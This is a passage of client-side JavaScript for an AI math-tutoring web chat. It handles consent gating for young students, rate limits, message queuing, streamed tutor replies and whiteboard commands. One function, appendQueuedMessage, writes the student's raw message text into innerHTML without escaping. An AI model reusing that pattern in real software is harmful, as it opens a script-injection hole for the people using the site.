            saveBtn.textContent = 'Saving…';
            try {
                const res = await csrfFetch('/api/user/settings', {
                    method: 'PATCH',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ dateOfBirth: value }),
                });
                const data = await res.json().catch(() => ({}));
                if (!res.ok) {
                    statusEl.textContent = data.message || 'Couldn’t save that — try again.';
                    return;
                }
                currentUser.dateOfBirth = value;
                const age = Math.floor((Date.now() - new Date(value).getTime()) / (365.25 * 24 * 60 * 60 * 1000));
                const msgEl = card.querySelector('.message');
                if (age < 13 && !currentUser.hasParentalConsent) {
                    msgEl.innerHTML = `<div style="font-weight:600; margin-bottom:6px;">Thanks! One more step — a grown-up's okay.</div>
                        <div style="font-size:.9rem; color:var(--clr-text-dim,#5b6876); margin-bottom:10px;">A parent or guardian needs to approve Mathmatix for you.</div>
                        <a href="/complete-profile.html" class="btn btn-primary" style="display:inline-block;">Set that up</a>`;
                } else {
                    msgEl.textContent = 'Thanks — all set! 🎉';
                    setTimeout(() => card.remove(), 3000);
                }
            } catch (err) {
                statusEl.textContent = 'Network hiccup — try again.';
            } finally {
                saveBtn.disabled = false;
                saveBtn.textContent = 'Save';
            }
        });
    }

    /**
     * Consent gate (403 { consentRequired }) — the server blocked this account
     * pending consent (CONSENT_ENFORCEMENT=enforce). Explain gently, route to
     * the onboarding consent flow, and disable input so the student doesn't
     * loop sending messages that will keep 403ing.
     */
    function showConsentRequiredPrompt(errorData) {
        const container = chatBox;
        if (!container) return;
        if (container.querySelector('.consent-required-banner')) return;

        // Its own colours: the shared system-error style put pink text on a
        // pink card here, and this is the one message the student must read.
        const banner = document.createElement('div');
        banner.className = 'message-container consent-required-banner';
        const msg = (errorData && errorData.message) ||
            'A parent or guardian needs to approve Mathmatix AI before tutoring can continue.';
        banner.innerHTML = `<div class="message" role="alert" style="text-align:center; background:#fff8e1; color:#3d2f00; border:1px solid #e0b100; border-radius:12px; padding:16px;">
            <i class="fas fa-user-shield" style="margin-right:6px;" aria-hidden="true"></i>
            <strong></strong>
            <div style="margin-top:6px; font-size:.92rem;">The next screen shows what is still needed and how a parent can approve.</div>
            <a href="/onboarding.html" class="btn btn-primary" style="display:inline-block; margin-top:12px;">See what's needed</a>
        </div>`;
        banner.querySelector('strong').textContent = msg;
        container.appendChild(banner);
        container.scrollTop = container.scrollHeight;

        // Nothing on this account works until a parent approves, so a trial
        // countdown across the top is noise (and it covered the header).
        const trialBanner = document.getElementById('trial-banner');
        if (trialBanner) trialBanner.remove();

        const sendBtn = document.getElementById('send-button');
        const chatInput = document.getElementById('user-input');
        if (sendBtn) {
            sendBtn.disabled = true;
            sendBtn.title = 'Approval needed to continue';
        }
        if (chatInput) {
            // A contenteditable div has no `disabled`.
            chatInput.setAttribute('contenteditable', 'false');
            chatInput.setAttribute('aria-disabled', 'true');
            chatInput.setAttribute('data-placeholder', 'Approval needed to continue');
        }
    }

    /**
     * Show a user-friendly rate-limit countdown instead of raw "Too many requests" error.
     * Displays a single message with a live countdown timer and auto-removes when done.
     */
    function showRateLimitCountdown(retryAfterSec, container) {
        if (!container) return;
        // Remove any existing rate-limit banner to avoid duplicates
        const existing = container.querySelector('.rate-limit-countdown');
        if (existing) existing.remove();

        const banner = document.createElement('div');
        banner.className = 'message-container system-error rate-limit-countdown';
        let remaining = retryAfterSec;
        const formatTime = (s) => {
            const m = Math.floor(s / 60);
            const sec = s % 60;
            return m > 0 ? `${m}m ${sec}s` : `${sec}s`;
        };
        banner.innerHTML = `<div class="message system-error" style="text-align:center;">
            <i class="fas fa-clock" style="margin-right:6px;"></i>
            <span>You're sending messages too quickly. You can try again in <strong class="rl-timer">${formatTime(remaining)}</strong>.</span>
        </div>`;
        container.appendChild(banner);
        container.scrollTop = container.scrollHeight;

        const timerEl = banner.querySelector('.rl-timer');
        const interval = setInterval(() => {
            remaining--;
            if (remaining <= 0) {
                clearInterval(interval);
                banner.remove();
                return;
            }
            if (timerEl) timerEl.textContent = formatTime(remaining);
        }, 1000);
    }

    /**
     * Queue a message for processing
     * Shows the message immediately as "queued" and processes when ready
     */
    function queueMessage(messageText, files, responseTime, opts) {
        opts = opts || {};
        const queuedMessage = {
            id: ++messageQueue.currentMessageId,
            text: messageText,
            files: files ? [...files] : [],
            responseTime: responseTime,
            // SILENT: send the turn to the tutor and render its reply, but never
            // paint a student bubble for it. Used by the WorkBoard's fill-in cards
            // (a scaffold the student completes + Checks): the tutor reacts to the
            // card's content without it looking like a typed chat message.
            silent: !!opts.silent,
            // Problem-region selection: {uploadId, region} naming where on a
            // docked source this turn's cropped image came from. Rides to the
            // server so the posed problem links back to the worksheet.
            sourceRef: opts.sourceRef || null,
            timestamp: Date.now()
        };

        messageQueue.queue.push(queuedMessage);
        console.log(`[MessageQueue] Message queued (ID: ${queuedMessage.id}, Queue length: ${messageQueue.queue.length})`);

        // Show queued message in UI with "queued" indicator if we're already
        // processing — never for a silent turn (it has no bubble at all).
        if (messageQueue.isProcessing && messageText && !queuedMessage.silent) {
            appendQueuedMessage(messageText, queuedMessage.id);
        }

        // Start processing if not already processing
        if (!messageQueue.isProcessing) {
            processMessageQueue();
        }
    }

    // Public: send a turn to the tutor WITHOUT rendering a student bubble. The
    // full pipeline still runs (the tutor reacts, board commands apply), so a
    // WorkBoard card can let the student act and have the tutor respond to it.
    window.sendSilentMessage = function (text) {
        text = (text == null ? '' : String(text)).trim();
        if (!text) return false;
        queueMessage(text, [], null, { silent: true });
        return true;
    };

    /**
     * Display a queued message in the chat with a visual indicator
     */
    function appendQueuedMessage(text, messageId) {
        if (!chatBox) return;

        // Create message container matching appendMessage structure
        const messageContainer = document.createElement("div");
        messageContainer.className = 'message-container user';
        messageContainer.setAttribute('data-queue-id', messageId);

        // Add user avatar (matching appendMessage logic)
        if (currentUser) {
            const avatar = document.createElement("div");
            avatar.className = "message-avatar";

            const myAvatarUrl = resolveAvatarUrl(currentUser);
            if (myAvatarUrl) {
                const avatarImg = document.createElement('img');
                avatarImg.src = myAvatarUrl;
                avatarImg.alt = 'My Avatar';
                // The picture comes from an avatar service a school filter may
                // block; a broken-image icon beside every message is worse
                // than the initial.
                avatarImg.onerror = () => { avatar.innerHTML = userInitialBadge(currentUser); };
                avatar.innerHTML = '';
                avatar.appendChild(avatarImg);
            } else {
                avatar.innerHTML = userInitialBadge(currentUser);
            }
            messageContainer.appendChild(avatar);
        }

        // Create the message bubble
        const bubble = document.createElement("div");
        bubble.className = 'message user queued';
        bubble.innerHTML = `
            <div class="queued-indicator">Queued - will send shortly</div>
            <span class="message-text">${text}</span>
        `;

        messageContainer.appendChild(bubble);
        chatBox.appendChild(messageContainer);
        chatBox.scrollTop = chatBox.scrollHeight;
    }

    /**
     * Process the message queue one message at a time
     */
    async function processMessageQueue() {
        if (messageQueue.isProcessing || messageQueue.queue.length === 0) {
            return;
        }

        messageQueue.isProcessing = true;

        while (messageQueue.queue.length > 0) {
            const message = messageQueue.queue.shift();
            console.log(`[MessageQueue] Processing message ID: ${message.id}`);

            // Remove queued indicator if this message was shown as queued
            const queuedElement = document.querySelector(`[data-queue-id="${message.id}"]`);
            if (queuedElement) {
                // Update to show it's being sent now
                const indicator = queuedElement.querySelector('.queued-indicator');
                if (indicator) {
                    indicator.textContent = 'Sending...';
                    indicator.style.color = '#4CAF50';
                }
            }

            try {
                await processQueuedMessage(message);
            } catch (error) {
                console.error('[MessageQueue] Error processing message:', error);
            }

            // Remove the queued message element (the real message was appended by processQueuedMessage)
            if (queuedElement) {
                queuedElement.remove();
            }
        }

        messageQueue.isProcessing = false;
        console.log('[MessageQueue] Queue empty, processing complete');
    }

    /**
     * Process a single queued message (the actual send logic)
     */
    async function processQueuedMessage(queuedMsg) {
        const messageText = queuedMsg.text;
        const responseTime = queuedMsg.responseTime;
        const queuedFiles = queuedMsg.files;

        // Show the student's uploaded files inline in their own bubble, straight
        // from the local File objects (no server round-trip). On a later history
        // reload these re-render from the persisted StudentUpload reference.
        const localAttachments = (queuedFiles || []).map(f => ({
            url: URL.createObjectURL(f),
            fileType: f.type === 'application/pdf' ? 'pdf' : 'image'
        }));

        // A SILENT turn never paints a student bubble — the tutor reacts to it
        // (e.g. a filled-in WorkBoard card) without it looking like a typed
        // message. Otherwise replace any "queued" placeholder and render the
        // real user message, including image-only sends (text empty, file attached).
        const queuedElement = document.querySelector(`[data-queue-id="${queuedMsg.id}"]`);
        if (queuedElement) queuedElement.remove();
        if (!queuedMsg.silent && (messageText || localAttachments.length)) {
            appendMessage(messageText || '', "user", null, false, localAttachments);
        }

        showThinkingIndicator(true);

        try {
            let response;

            // RAPPORT BUILDING MODE: Route to rapport endpoint — but never from
            // inside a course. Rapport is the open-tutoring get-to-know-you, and
            // it ends in a placement pitch; a new account that went straight
            // into the ACT course had its review turns sent here instead of to
            // the course, then got "What would you like to work on?" (external
            // audit, 2026-10-07).
            const inCourse = !!(window.courseManager && window.courseManager.activeCourseSessionId);
            if (isRapportBuilding && !inCourse && queuedFiles.length === 0) {
                response = await csrfFetch('/api/rapport/respond', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ message: messageText }),
                    credentials: 'include'
                });

                if (!response.ok) {
                    const errorData = await response.json().catch(() => ({}));

                    // Rapport turns are metered like regular chat — show the same
                    // upgrade prompt on 402 instead of a raw error bubble.
                    if (response.status === 402 && (errorData.usageLimitReached || errorData.premiumFeatureBlocked)) {
                        showThinkingIndicator(false);
                        showUpgradePrompt(errorData);
                        return;
                    }

                    const errorMessage = errorData.message || errorData.error || `Server error: ${response.status}`;
                    throw new Error(errorMessage);
                }

                const data = await response.json();

                // Update rapport status
                if (data.rapportComplete) {
                    isRapportBuilding = false;
                    console.log('[Rapport] Building complete!');
                }

                // Display AI response
                appendMessage(data.message, "ai");

                // If rapport is complete, show assessment pitch
                if (data.triggerAssessment) {
                    setTimeout(() => showAssessmentPitch(), 1000);
                }

                showThinkingIndicator(false);
                return;
            }

            // Auto-detect the user's IANA timezone so the streak day-boundary
            // math respects the student's local day, not server UTC.
            let clientTimezone = null;
            try { clientTimezone = Intl.DateTimeFormat().resolvedOptions().timeZone; } catch {}

            // Bound the request with an AbortController so a silently-dead
            // SSE connection (proxy closed the socket mid-stream) can't park
            // the "thinking…" indicator forever. The idle timer below resets
            // on every reader.read() return; if more than STREAM_IDLE_MS
            // elapses with no bytes (the server's : ping keepalive should
            // arrive every 15s), we abort and show a retry-able error.
            var STREAM_IDLE_MS = 90 * 1000;
            var streamAbort = (typeof AbortController !== 'undefined') ? new AbortController() : null;
            var streamSignal = streamAbort ? streamAbort.signal : undefined;

            // All chat goes through /api/chat — files, courses, and regular chat
            if (queuedFiles.length > 0) {
                console.log(`[Frontend] Sending ${queuedFiles.length} file(s) to /api/chat`);

                const formData = new FormData();

                // Append all files
                queuedFiles.forEach((file, index) => {
                    formData.append(index === 0 ? 'file' : `file${index}`, file);
                });

                formData.append('message', messageText);
                formData.append('fileCount', queuedFiles.length);

                if (queuedMsg.sourceRef) {
                    formData.append('sourceRef', JSON.stringify(queuedMsg.sourceRef));
                }

                if (responseTime !== null) {
                    formData.append('responseTime', responseTime);
                }

                if (clientTimezone) formData.append('clientTimezone', clientTimezone);

                response = await csrfFetch("/api/chat", {
                    method: "POST",
                    body: formData,
                    credentials: 'include',
                    signal: streamSignal
                });
            } else {
                // Regular chat (no files) — same endpoint for courses and main chat
                const payload = { message: messageText };

                if (responseTime !== null) {
                    payload.responseTime = responseTime;
                }

                if (clientTimezone) payload.clientTimezone = clientTimezone;

                response = await csrfFetch('/api/chat?stream=true', {
                    method: "POST",
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify(payload),
                    credentials: 'include',
                    signal: streamSignal
                });
            }

            if (!response.ok) {
                const errorData = await response.json().catch(() => ({}));

                // Handle usage limit (402) — show upgrade prompt and disable input
                if (response.status === 402 && (errorData.usageLimitReached || errorData.premiumFeatureBlocked)) {
                    showThinkingIndicator(false);
                    showUpgradePrompt(errorData);

                    // Disable chat input so user can't loop sending messages that will 402
                    const sendBtn = document.getElementById('send-button');
                    const chatInput = document.getElementById('chat-input');
                    if (sendBtn) {
                        sendBtn.disabled = true;
                        sendBtn.title = 'Upgrade to continue chatting';
                    }
                    if (chatInput && errorData.usageLimitReached) {
                        chatInput.placeholder = 'Free time used up — upgrade to Mathmatix+ to continue';
                        chatInput.disabled = true;
                    }
                    return;
                }

                // Handle consent gate (403) — CONSENT_ENFORCEMENT=enforce blocked
                // this account. Route to the consent flow instead of a raw error.
                if (response.status === 403 && errorData.consentRequired) {
                    showThinkingIndicator(false);
                    showConsentRequiredPrompt(errorData);
                    return;
                }

                // Handle rate limiting (429) — show countdown instead of raw error
                if (response.status === 429) {
                    showThinkingIndicator(false);
                    const retryAfterSec = errorData.retryAfter || 60;
                    showRateLimitCountdown(retryAfterSec, chatBox);
                    return;
                }

                const errorMessage = errorData.message || errorData.error || `Server error: ${response.status}`;
                throw new Error(errorMessage);
            }

            // Update free time indicator from response headers (AI processing time only)
            const freeRemainingHeader = response.headers.get('X-Free-Remaining-Seconds');
            if (freeRemainingHeader !== null && typeof updateFreeTimeIndicator === 'function') {
                const remaining = parseInt(freeRemainingHeader, 10);
                if (!isNaN(remaining)) {
                    updateFreeTimeIndicator({ secondsRemaining: remaining, limitReached: remaining <= 0 });

                    // Show escalating warnings before time runs out
                    if (remaining <= 30 && remaining > 0 && !window._warned30s) {
                        window._warned30s = true;
                        showToast('Last message! Your free time is almost up.', 'warning');
                    } else if (remaining <= 120 && remaining > 30 && !window._warned2m) {
                        window._warned2m = true;
                        showToast('About 2 minutes of AI time remaining this month.', 'warning');
                    } else if (remaining <= 300 && remaining > 120 && !window._warned5m) {
                        window._warned5m = true;
                        showToast('5 minutes of free AI time left this month.', 'info');
                    }
                }
            }

            // Check if response is SSE stream (text/event-stream)
            const contentType = response.headers.get('Content-Type') || '';
            let data;
            // Declared out here (not inside the stream branch) because the
            // post-stream dead-air guard below reads `!streamRef` — with a
            // block-scoped `let`, that read threw "streamRef is not defined"
            // on every streamed turn (the error surfaced *after* the reply
            // rendered, since finalize runs inside the branch).
            let streamRef = null;

            if (contentType.includes('text/event-stream')) {
                // Read SSE stream: show words as they arrive
                // Don't create the bubble yet — wait until first chunk arrives
                // to avoid showing a blank pill during pipeline processing.
                let fullText = '';
                let completeData = null;

                const reader = response.body.getReader();
                const decoder = new TextDecoder();
                let buffer = '';

                // Idle-watchdog: if no bytes arrive for STREAM_IDLE_MS (well
                // above the server's 15s keepalive cadence), the connection
                // is silently dead. Abort the fetch so the outer catch can
                // surface an error instead of leaving "thinking…" forever.
                let streamIdleTimer = null;
                function resetStreamIdleTimer() {
                    if (streamIdleTimer) clearTimeout(streamIdleTimer);
                    if (!streamAbort) return;
                    streamIdleTimer = setTimeout(() => {
                        console.warn(`[Stream] No bytes received in ${STREAM_IDLE_MS}ms — aborting`);
                        try { streamAbort.abort(); } catch { /* already aborted */ }
                    }, STREAM_IDLE_MS);
                }
                resetStreamIdleTimer();

                while (true) {
                    const { done, value } = await reader.read();
                    resetStreamIdleTimer();
                    if (done) {
                        if (streamIdleTimer) clearTimeout(streamIdleTimer);
                        break;
                    }

                    buffer += decoder.decode(value, { stream: true });
                    const lines = buffer.split('\n');
                    buffer = lines.pop(); // Keep incomplete line in buffer

                    for (const line of lines) {
                        if (!line.startsWith('data: ')) continue;
                        try {
                            const event = JSON.parse(line.slice(6));
                            if (event.type === 'chunk' && event.content) {
                                // Create the bubble on first real content
                                if (!streamRef) {
                                    showThinkingIndicator(false);
                                    streamRef = startStreamingMessage();
                                }
                                fullText += event.content;
                                appendStreamingChunk(streamRef, event.content);
                            } else if (event.type === 'status' && event.stage) {
                                // Pipeline stage marker — refine the thinking
                                // label while the student waits (real stages,
                                // never fake progress).
                                setThinkingStatus(event.stage);
                            } else if (event.type === 'session_rolled') {
                                // The idle gap outlived the session window: the
                                // server started a new conversation. Drop the
                                // previous one's transcript and board before the
                                // reply lands on top of them.
                                applySessionRollover(event.data && event.data.conversationId, event.data && event.data.recap);
                            } else if (event.type === 'replacement' && event.content) {
                                // Server sent a replacement (e.g., after streaming fallback)
                                if (!streamRef) {
                                    showThinkingIndicator(false);
                                    streamRef = startStreamingMessage();
                                }
                                fullText = event.content;
                                if (streamRef && streamRef.textNode) {
                                    streamRef.textNode.innerHTML = renderMarkdownMath(event.content);
                                }
                            } else if (event.type === 'tool_use' && event.name) {
                                // Structured visual tool call — render inline immediately.
                                if (!streamRef) {
                                    showThinkingIndicator(false);
                                    streamRef = startStreamingMessage();
                                }
                                if (window.inlineChatVisuals && typeof window.inlineChatVisuals.renderFromToolCall === 'function') {
                                    try {
                                        const toolHtml = window.inlineChatVisuals.renderFromToolCall(event.name, event.input || {});
                                        if (toolHtml && streamRef && streamRef.textNode) {
                                            const wrapper = document.createElement('div');
                                            wrapper.className = 'icv-tool-output';
                                            wrapper.innerHTML = toolHtml;
                                            streamRef.textNode.appendChild(wrapper);
                                            // Canvas renderers (graphs, number lines, etc.) require an
                                            // explicit init pass after the HTML hits the DOM, matching
                                            // the post-processMessage path at line ~2350.
                                            if (typeof window.inlineChatVisuals.initializeVisuals === 'function') {
                                                setTimeout(() => {
                                                    try {
                                                        window.inlineChatVisuals.initializeVisuals(wrapper);
                                                    } catch (initErr) {
                                                        console.error('[Stream] tool_use initializeVisuals failed:', initErr);
                                                    }
                                                }, 50);
                                            }
                                        }
                                    } catch (toolErr) {
                                        console.error('[Stream] tool_use render failed:', toolErr);
                                    }
                                }
                            } else if (event.type === 'complete' && event.data) {
                                completeData = event.data;
                            } else if (event.type === 'error') {
                                throw new Error(event.message || 'Stream error');
                            }
                        } catch (parseErr) {
                            if (parseErr.message === 'Stream error' || parseErr.message?.includes('Stream')) throw parseErr;
                            // Ignore malformed SSE lines
                        }
                    }
                }

                // Hide thinking indicator if no chunks arrived
                if (!streamRef) {
                    showThinkingIndicator(false);
                }

                // Use the complete data from the server, or build minimal data from streamed text
                data = completeData || { text: fullText };

                // Finalize the streaming message with the verified text from
                // the server (which ran normalizeLatex) instead of raw chunks
                if (streamRef) {
                    finalizeStreamingMessage(streamRef, data.text || fullText);
                }
            } else {
                // Non-streaming: parse JSON as before
                data = await response.json();
            }

            // QA P1-7: refresh the AI-time meter from the POST-response balance
            // the server computed for THIS turn (freeWeeklySecondsRemaining).
            // The X-Free-Remaining-Seconds header is set by usageGate BEFORE the
            // turn's AI time is measured, so the pill lagged a full turn and
            // "didn't move". This value already has the current turn deducted.
            // Merge the cached usage so the "Resets in…" line survives the update.
            if (data && typeof data.freeWeeklySecondsRemaining === 'number' &&
                typeof updateFreeTimeIndicator === 'function') {
                const prevUsage = (window._billingStatus && window._billingStatus.usage) || {};
                updateFreeTimeIndicator({
                    ...prevUsage,
                    secondsRemaining: data.freeWeeklySecondsRemaining,
                    limitReached: data.freeWeeklySecondsRemaining <= 0,
                });
            }

            // Process AI response (same logic as original sendMessage)
            let aiText = data.text || '';
            const wasStreamed = contentType.includes('text/event-stream');

            // Non-streaming turns learn about a session rollover here; streaming
            // ones already got the `session_rolled` event before the first chunk.
            if (!wasStreamed && data.sessionRolled) {
                applySessionRollover(data.conversationId, data.sessionRecap);
            }
            let graphData = null;
            const graphRegex = /\[GRAPH:(\{[^}]*\})\]/;
            const graphMatch = aiText.match(graphRegex);
            if (graphMatch) {
                try {
                    aiText = aiText.replace(graphRegex, "").trim();
                    graphData = JSON.parse(graphMatch[1]);
                } catch (e) { console.error("Failed to parse graph JSON:", e); }
            }

            // Process diagram commands
            if (window.diagramDisplay) {
                try {
                    aiText = await window.diagramDisplay.processMessage(aiText);
                } catch (error) {
                    console.error('[Diagrams] Error processing diagrams:', error);
                }
            }

            // Process inline chat visuals
            let hasInlineVisuals = false;
            if (window.inlineChatVisuals) {
                try {
                    const visualResult = window.inlineChatVisuals.processMessage(aiText);
                    aiText = visualResult.html;
                    hasInlineVisuals = visualResult.hasVisuals;
                } catch (error) {
                    console.error('[InlineChatVisuals] Error processing visuals:', error);
                }
            }

            // Final safety net: remove any visual command tag NO renderer handled
            // (e.g. [DIAGRAM:...] when diagram-display isn't loaded), so the student
            // never sees raw bracket gibberish. Narrow whitelist — never touches
            // interval notation like [0, 3] or LaTeX.
            if (window.StripVisualTags) {
                try {
                    aiText = window.StripVisualTags.stripUnrenderedVisualTags(aiText);
                } catch (error) {
                    console.error('[StripVisualTags] Error stripping leftover tags:', error);
                }
            }

            // Only append if we didn't already stream the message into the DOM.
            // The `!streamRef` case guards against silent dead-air: a streamed
            // response can arrive as a `complete` event with NO prior `chunk`
            // (e.g. the server's pipeline-exception fallback ships its reply only
            // in `complete`), so no bubble was ever created. Without this, the
            // text in data.text is dropped with no error — the student sees
            // nothing. Only append when there's actual prose, so a legitimate
            // "tutor only drew on the board" turn stays correctly silent.
            if (!wasStreamed || (!streamRef && aiText && aiText.trim())) {
                appendMessage(aiText, "ai", graphData, data.isMasteryQuiz);
            } else if (hasInlineVisuals) {
                // Streaming already inserted the message, but visual commands
                // were processed after finalization. Re-render the streamed
                // message with the visual HTML so graphs/charts appear.
                const messageElements = document.querySelectorAll('.message.ai');
                const latestMessage = messageElements[messageElements.length - 1];
                if (latestMessage) {
                    const textNode = latestMessage.querySelector('.message-text');
                    if (textNode) {
                        textNode.innerHTML = renderMarkdownMath(aiText);
                    }
                }
            }

            // Apply IEP accommodations to this response
            handleIepResponseFeatures(data.iepFeatures);

            // Age-tier auto-read-aloud for K-2 (if IEP didn't already trigger it)
            if (!data.iepFeatures?.autoReadAloud && getTierAutoReadAloud()) {
                const messages = document.querySelectorAll('.message.ai');
                const latest = messages[messages.length - 1];
                if (latest && window.TUTOR_CONFIG) {
                    const tutor = window.TUTOR_CONFIG[currentUser?.selectedTutorId] || window.TUTOR_CONFIG['default'];
                    const rawText = latest.dataset.rawText || latest.querySelector('.message-text')?.textContent || '';
                    const speakableText = generateSpeakableText(rawText);
                    if (speakableText) {
                        setTimeout(() => playAudio(speakableText, tutor?.cartesiaVoiceId, latest.id), 400);
                    }
                }
            }

            // Show IEP goal progress notifications to student
            handleIepGoalUpdates(data.iepGoalUpdates);

            // Initialize inline visuals after message is in DOM
            if (hasInlineVisuals && window.inlineChatVisuals) {
                const messageElements = document.querySelectorAll('.message.ai');
                const latestMessage = messageElements[messageElements.length - 1];
                if (latestMessage) {
                    setTimeout(() => {
                        window.inlineChatVisuals.initializeVisuals(latestMessage);
                        renderMathInElement(latestMessage);
                        // The picture is told in order (visual-motion.js), and the re-render above
                        // replaced the equations math-morph was building, so it starts over on the new ones.
                        try {
                            if (window.VisualMotion) window.VisualMotion.play(latestMessage);
                            if (window.MathMorph) window.MathMorph.play(latestMessage);
                        } catch { /* never block a reply on an animation */ }
                    }, 100);
                }
            }

            // Launch the real practice-ACT runner when the course tutor signalled
            // it (student confirmed). Opens the timed, auto-scored test that feeds
            // the bootcamp plan — instead of the tutor improvising questions.
            // launchPracticeTest says WHICH test: the active prep course's
            // exam ('act' | 'sat' | 'psat' | 'preact'); older servers send only
            // the flag (ACT). act-test.js openPracticeTest routes the key.
            if (data.launchPracticeAct) {
                const key = data.launchPracticeTest || 'act';
                const openTest = window.openPracticeTest
                    ? () => window.openPracticeTest(key)
                    : (key === 'sat' ? window.openSatTest : window.openActTest);
                if (openTest) setTimeout(() => openTest(), 400); // let the tutor's confirming reply render first
            }

            // Test-out (Fix B): the student asked to prove they know this skill.
            // Drop an in-chat challenge card under the tutor's set-up reply.
            if (data.launchChallenge && data.launchChallenge.skillId && window.MMChallengeCard) {
                const _sid = data.launchChallenge.skillId;
                setTimeout(() => window.MMChallengeCard.launch(_sid), 400);
            }

            // Server withheld course teaching because a REQUIRED baseline (e.g. the
            // ACT practice test) isn't done — surface the baseline card under the
            // tutor's message so the student can start it. We do NOT auto-open the
            // runner: its 50-min timer starts the instant it opens, so the student
            // taps the card's CTA when ready. The card's CTA calls openActTest.
            if (data.baselineRequired && data.diagnostic &&
                window.courseManager && typeof window.courseManager.showDiagnosticCard === 'function') {
                setTimeout(() => window.courseManager.showDiagnosticCard(data.diagnostic), 400);
            }

            // Render interactive graph tool if AI requested one
            if (data.graphTool && window.GraphTool) {
                const messageElements = document.querySelectorAll('.message.ai');
                const latestMessage = messageElements[messageElements.length - 1];
                if (latestMessage) {
                    const graphContainer = document.createElement('div');
                    graphContainer.className = 'graph-tool-container';
                    latestMessage.appendChild(graphContainer);

                    new GraphTool(graphContainer, {
                        ...data.graphTool,
                        onSubmit: (result) => {
                            // Send student's graph as a chat message
                            const msg = `[Graph Response] I plotted points (${result.points[0].x}, ${result.points[0].y}) and (${result.points[1].x}, ${result.points[1].y}). ` +
                                `Slope: ${result.slope != null ? result.slope : 'undefined'}. ` +
                                `Y-intercept: ${result.yIntercept != null ? result.yIntercept : 'N/A'}. ` +
                                `My line: ${result.equation}`;
                            // Insert into chat input and auto-send
                            const chatInput = document.getElementById('chat-input');
                            if (chatInput) {
                                chatInput.value = msg;
                                const sendBtn = document.querySelector('.send-button') || document.getElementById('send-button');
                                if (sendBtn) sendBtn.click();
                            }
                        }
                    });

                    // Scroll to show the graph
                    const chatBox = document.getElementById('chat-box');
                    if (chatBox) chatBox.scrollTop = chatBox.scrollHeight;
                }
            }

            // Notify whiteboard-chat layout manager
            if (window.whiteboardChatLayout) {
                document.dispatchEvent(new CustomEvent('newAIMessage', { detail: { message: aiText } }));
            }

            // Board-first chat integration
            if (data.boardContext && window.chatBoardController) {
                const messageElements = document.querySelectorAll('.message.ai');
                const latestMessage = messageElements[messageElements.length - 1];
                if (latestMessage) {
                    window.chatBoardController.enhanceChatMessage(latestMessage, 'ai', data.boardContext);
                }
            }

            if (data.drawingSequence && typeof renderDrawing === 'function') {
                // Render as collapsed thumbnail in chat, click to open full whiteboard
                const messageElements = document.querySelectorAll('.message.ai');
                const latestMessage = messageElements[messageElements.length - 1];
                if (latestMessage) {
                    const thumbnail = createDrawingThumbnail(data.drawingSequence);
                    latestMessage.appendChild(thumbnail);
                } else {
                    // Fallback: open whiteboard directly if no message element found
                    renderDrawing(data.drawingSequence);
                }
            }

            // Execute visual teaching commands
            if (data.visualCommands && window.visualTeachingHandler) {
                try {
                    await window.visualTeachingHandler.executeCommands(data.visualCommands);
                } catch (error) {
                    console.error('[VisualTeaching] Failed to execute commands:', error);
                }
            }

            // Phase B: execute server-emitted <BOARD> commands against
            // the embedded WorkBoard. The pipeline pre-guards these
            // against the #1 rule; this handler just dispatches.
            // Skip when the Living Workspace is on — it owns the board slot
            // now (the legacy board is hidden), so running this handler would
            // just double-process commands into invisible DOM.
            const lwsOwnsBoard = !!(window.LWS_CHAT && typeof window.LWS_CHAT.isOn === 'function' && window.LWS_CHAT.isOn());
            if (!lwsOwnsBoard && Array.isArray(data.boardCommands) && data.boardCommands.length > 0 && window.BoardCommandHandler) {
                try {
                    window.BoardCommandHandler.executeBoardCommands(data.boardCommands);
                } catch (error) {
                    console.error('[BoardCommandHandler] Failed to execute commands:', error);
                }
            }

            // Living Workspace preview (M-B): when the flag is on, mirror the
            // SAME already-guarded board commands onto the new surface beside
            // the old board. No-op when the flag is off. (QA: continue the
            // workspace build — see /js/living-workspace/chat-workspace.js)
            if (window.LWS_CHAT && window.LWS_CHAT.isOn() && Array.isArray(data.boardCommands)) {
                try {
                    window.LWS_CHAT.applyBoardCommands(data.boardCommands);
                } catch (error) {
                    console.error('[LWS_CHAT] applyBoardCommands failed:', error);
                }
            }

            // Source Cards (spec §5.1): uploads that arrived on this turn dock
            // onto the board instead of living only in the transcript.
            if (window.LWS_CHAT && window.LWS_CHAT.isOn() && Array.isArray(data.sourceUploads) && data.sourceUploads.length > 0) {
                try {
                    window.LWS_CHAT.addSources(data.sourceUploads);
                } catch (error) {
                    console.error('[LWS_CHAT] addSources failed:', error);
                }
            }

            // Source↔problem link (spec §5.4): the server says whether the
            // in-focus problem is tied to a worksheet region. Painted every
            // turn, so it appears when stamped and never lingers stale.
            if (window.LWS_CHAT && window.LWS_CHAT.isOn() && 'boardSource' in data) {
                try {
                    window.LWS_CHAT.setProblemSource(data.boardSource || null);
                } catch (error) {
                    console.error('[LWS_CHAT] setProblemSource failed:', error);
                }
            }

            // Tutor pointing (§8): make the named board line glow. AFTER
            // applyBoardCommands so a point at a line drawn THIS turn lands.
            if (window.LWS_CHAT && window.LWS_CHAT.isOn() && data.boardPoint) {
                try {
                    window.LWS_CHAT.pointAt(data.boardPoint);
                } catch (error) {
                    console.error('[LWS_CHAT] pointAt failed:', error);
                }
            }

            // Tutor-offered notebook idea (§7.6): promotion is consented — the
            // student clicks to save, nothing is stored silently.
            if (data.ideaSuggestion && data.ideaSuggestion.body) {
                try { appendIdeaSaveOffer(data.ideaSuggestion, data.currentSkillId || null); }
                catch (error) { console.error('[notebook] idea offer failed:', error); }
            }

            // Notebook cards minted this turn (spec §7): a captured AHA moment
            // or an activated "Watch for This" reminder. Celebrate briefly —
            // the cards themselves live in the notebook, not the chat.
            if (Array.isArray(data.learningCards) && data.learningCards.length > 0 && typeof showToast === 'function') {
                data.learningCards.forEach((card, i) => {
                    const icon = card.type === 'aha' ? '✨' : '📌';
                    setTimeout(() => {
                        try { showToast(`${icon} Saved to your notebook — ${card.title}`, 5000); }
                        catch (err) { console.error('[notebook] toast failed:', err); }
                    }, i * 1200);
                });
            }

            // Phase C: execute server-emitted <XP> ceremony commands
            // (confetti + optional gold caption). Pipeline caps the batch
            // at 3 so a runaway model can't confetti-bomb the chat.
            if (Array.isArray(data.xpCommands) && data.xpCommands.length > 0 && window.XpTagHandler) {
                try {
                    window.XpTagHandler.executeXpCommands(data.xpCommands);
                } catch (error) {
